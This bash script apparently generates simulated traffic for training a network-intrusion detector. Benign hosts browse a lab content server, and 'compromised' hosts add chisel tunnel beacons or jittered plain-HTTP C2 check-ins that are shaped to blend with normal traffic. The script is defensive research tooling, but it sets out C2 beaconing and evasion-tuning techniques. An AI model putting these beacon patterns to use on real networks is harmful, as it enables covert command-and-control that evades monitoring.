#!/usr/bin/env bash
# Runs INSIDE one host's network namespace (via `ip netns exec`), so every
# request it makes sources from that host's IP. Drives one simulated host for a
# whole episode:
#   - benign browsing to the c2 content server for the full capture (every host)
#   - if compromised: after the warmup, intermittent chisel C2 beacons for the
#     attack window (ATT&CK T1571/T1572/T1095), on top of the benign browsing
#
# A compromised host browsing normally too is the point: the model must separate
# the tunnel flows from the host's own benign flows, not just flag "talked to c2".
#
# Usage: host_agent.sh <role> <c2_ip> <benign_port> <tunnel_port> \
#                      <total_s> <warmup_s> <attack_s> <stop_file> <log_prefix>
# Env (per-host knobs, set by the launcher from the plan):
#   REQUESTS_PER_MIN JITTER_PCT                         (benign)
#   CHECK_IN_INTERVAL_S C2_JITTER_PCT PAYLOAD_BYTES REQUESTS_PER_CHECKIN  (tunnel)

set -uo pipefail

ROLE="${1:?role}"; C2_IP="${2:?c2_ip}"; BENIGN_PORT="${3:?benign_port}"
TUNNEL_PORT="${4:?tunnel_port}"; TOTAL_S="${5:?total_s}"; WARMUP_S="${6:?warmup_s}"
ATTACK_S="${7:?attack_s}"; STOP_FILE="${8:?stop_file}"; LOG_PREFIX="${9:?log_prefix}"

REQUESTS_PER_MIN="${REQUESTS_PER_MIN:-12}"
JITTER_PCT="${JITTER_PCT:-40}"
CHECK_IN_INTERVAL_S="${CHECK_IN_INTERVAL_S:-30}"
C2_JITTER_PCT="${C2_JITTER_PCT:-20}"
PAYLOAD_BYTES="${PAYLOAD_BYTES:-512}"
REQUESTS_PER_CHECKIN="${REQUESTS_PER_CHECKIN:-3}"
SERVICE_PORT_MATCH="${SERVICE_PORT_MATCH:-0}"

# ── Benign browsing (background, runs for the whole capture) ─────────────────────
benign_browse() {
    C2_IP="$C2_IP" PORT="$BENIGN_PORT" RPM="$REQUESTS_PER_MIN" JIT="$JITTER_PCT" \
    STOP="$STOP_FILE" TOTAL="$TOTAL_S" python3 - <<'PY'
import os, time, json, random, urllib.request, urllib.error
host=os.environ["C2_IP"]; port=os.environ["PORT"]
rpm=float(os.environ["RPM"]); jit=float(os.environ["JIT"])/100.0
stop=os.environ["STOP"]; total=float(os.environ["TOTAL"])
base=f"http://{host}:{port}"
interval=60.0/rpm if rpm>0 else 5.0
# Varied paths -> varied response sizes (content_server is path-deterministic),
# so benign flows have a realistic spread instead of one uniform shape.
tmpl=["/", "/index.html", "/news/{n}", "/articles/{n}", "/search?q=item{n}",
      "/products/{n}", "/images/img{n}.png", "/profile/user{n}", "/docs/page{n}",
      "/api/v1/items/{n}", "/cart", "/login", "/about"]
end=time.time()+total; n=0
while time.time()<end and not os.path.exists(stop):
    p=random.choice(tmpl).format(n=random.randint(1,9999))
    method,data,hdr=("GET",None,{})
    if random.random()<0.2:
        method,data,hdr=("POST", json.dumps({"q":random.randint(1,999)}).encode(),
                         {"Content-Type":"application/json"})
    try:
        urllib.request.urlopen(urllib.request.Request(base+p,data=data,headers=hdr,method=method),timeout=10).read()
        n+=1
    except (urllib.error.URLError, OSError) as e:
        print(f"benign error: {e}", flush=True)
    time.sleep(max(0.2, interval*(1+random.uniform(-jit,jit))))
print(f"benign made {n} requests", flush=True)
PY
}

# ── Tunnel beacons (compromised only, during the attack window) ──────────────────
tunnel_beacons() {
    local local_port=19000 payload end up cpid
    payload="$(head -c "$PAYLOAD_BYTES" /dev/zero | tr '\0' 'x')"
    end=$(( $(date +%s) + ATTACK_S ))
    while [[ $(date +%s) -lt $end ]] && [[ ! -e "$STOP_FILE" ]]; do
        # bring the tunnel up: 127.0.0.1:local_port -> (via c2) -> c2:127.0.0.1:benign_port
        nohup chisel client "${C2_IP}:${TUNNEL_PORT}" \
            "${local_port}:127.0.0.1:${BENIGN_PORT}" >>"${LOG_PREFIX}.chisel.log" 2>&1 &
        cpid=$!
        up=false
        for _ in $(seq 1 10); do
            curl -s -o /dev/null "http://127.0.0.1:${local_port}/hello" && { up=true; break; }
            sleep 0.5
        done
        if $up; then
            for _ in $(seq 1 "$REQUESTS_PER_CHECKIN"); do
                curl -s -o /dev/null --data "$payload" \
                    -H "Content-Type: application/octet-stream" \
                    "http://127.0.0.1:${local_port}/submit" || true
            done
        fi
        kill "$cpid" 2>/dev/null || true; wait "$cpid" 2>/dev/null || true
        local remaining=$(( end - $(date +%s) ))
        [[ $remaining -le 0 ]] && break
        local secs
        secs="$(python3 -c "import random;i=float('${CHECK_IN_INTERVAL_S}');j=float('${C2_JITTER_PCT}')/100.0;r=float('${remaining}');print(max(0.0,min(i*(1+random.uniform(-j,j)),r)))")"
        sleep "$secs"
    done
    pkill -x chisel 2>/dev/null || true
}

# -- Quiet HTTP beacon (compromised + service_port_match; plain HTTP, no tunnel) --
# A realistic C2 check-in: plain HTTP to the c2 sink on TUNNEL_PORT, so the sensor
# records service=http exactly like benign browsing, with small/varied requests
# whose byte+packet counts overlap ordinary traffic. The remaining tell is the
# RHYTHM of the check-ins (a regular interval), which per-flow features do not
# expose -- that is deliberate (see docs/episodes.md: perceiving rhythm is phase 2).
http_beacon() {
    C2_IP="$C2_IP" PORT="$TUNNEL_PORT" CI="$CHECK_IN_INTERVAL_S" CJ="$C2_JITTER_PCT" \
    PB="$PAYLOAD_BYTES" RPC="$REQUESTS_PER_CHECKIN" ATTACK_S="$ATTACK_S" STOP="$STOP_FILE" \
    python3 - <<'PY'
import os, time, random, urllib.request, urllib.error
host=os.environ["C2_IP"]; port=os.environ["PORT"]
ci=float(os.environ["CI"]); cj=float(os.environ["CJ"])/100.0
pb=int(os.environ["PB"]); rpc=int(os.environ["RPC"])
attack=float(os.environ["ATTACK_S"]); stop=os.environ["STOP"]
base=f"http://{host}:{port}"
end=time.time()+attack; n=0
# One check-in = a short burst of small requests: poll for "tasks" and now and
# then post a small result. Varied paths -> varied response sizes, small payloads
# -> byte/packet shapes that overlap benign browsing. The regular INTERVAL between
# check-ins is the realistic signal, not any single flow's size.
while time.time()<end and not os.path.exists(stop):
    for _ in range(max(1, rpc)):
        poll=f"/task?id={random.randint(1,9999)}"
        try:
            urllib.request.urlopen(base+poll, timeout=10).read(); n+=1
        except (urllib.error.URLError, OSError) as e:
            print(f"beacon poll error: {e}", flush=True)
        if random.random()<0.5:
            data=b"x"*max(1, int(pb*random.uniform(0.5,1.0)))
            try:
                req=urllib.request.Request(base+"/submit", data=data,
                    headers={"Content-Type":"application/octet-stream"}, method="POST")
                urllib.request.urlopen(req, timeout=10).read(); n+=1
            except (urllib.error.URLError, OSError) as e:
                print(f"beacon post error: {e}", flush=True)
    remaining=end-time.time()
    if remaining<=0: break
    time.sleep(max(0.0, min(ci*(1+random.uniform(-cj,cj)), remaining)))
print(f"beacon made {n} requests", flush=True)
PY
}

benign_browse >>"${LOG_PREFIX}.benign.log" 2>&1 &
bpid=$!

if [[ "$ROLE" == "compromised" ]]; then
    sleep "$WARMUP_S"
    if [[ ! -e "$STOP_FILE" ]]; then
        if [[ "$SERVICE_PORT_MATCH" == "1" ]]; then
            http_beacon >>"${LOG_PREFIX}.tunnel.log" 2>&1   # quiet plain-HTTP C2
        else
            tunnel_beacons >>"${LOG_PREFIX}.tunnel.log" 2>&1  # loud chisel tunnel
        fi
    fi
fi

wait "$bpid" 2>/dev/null || true
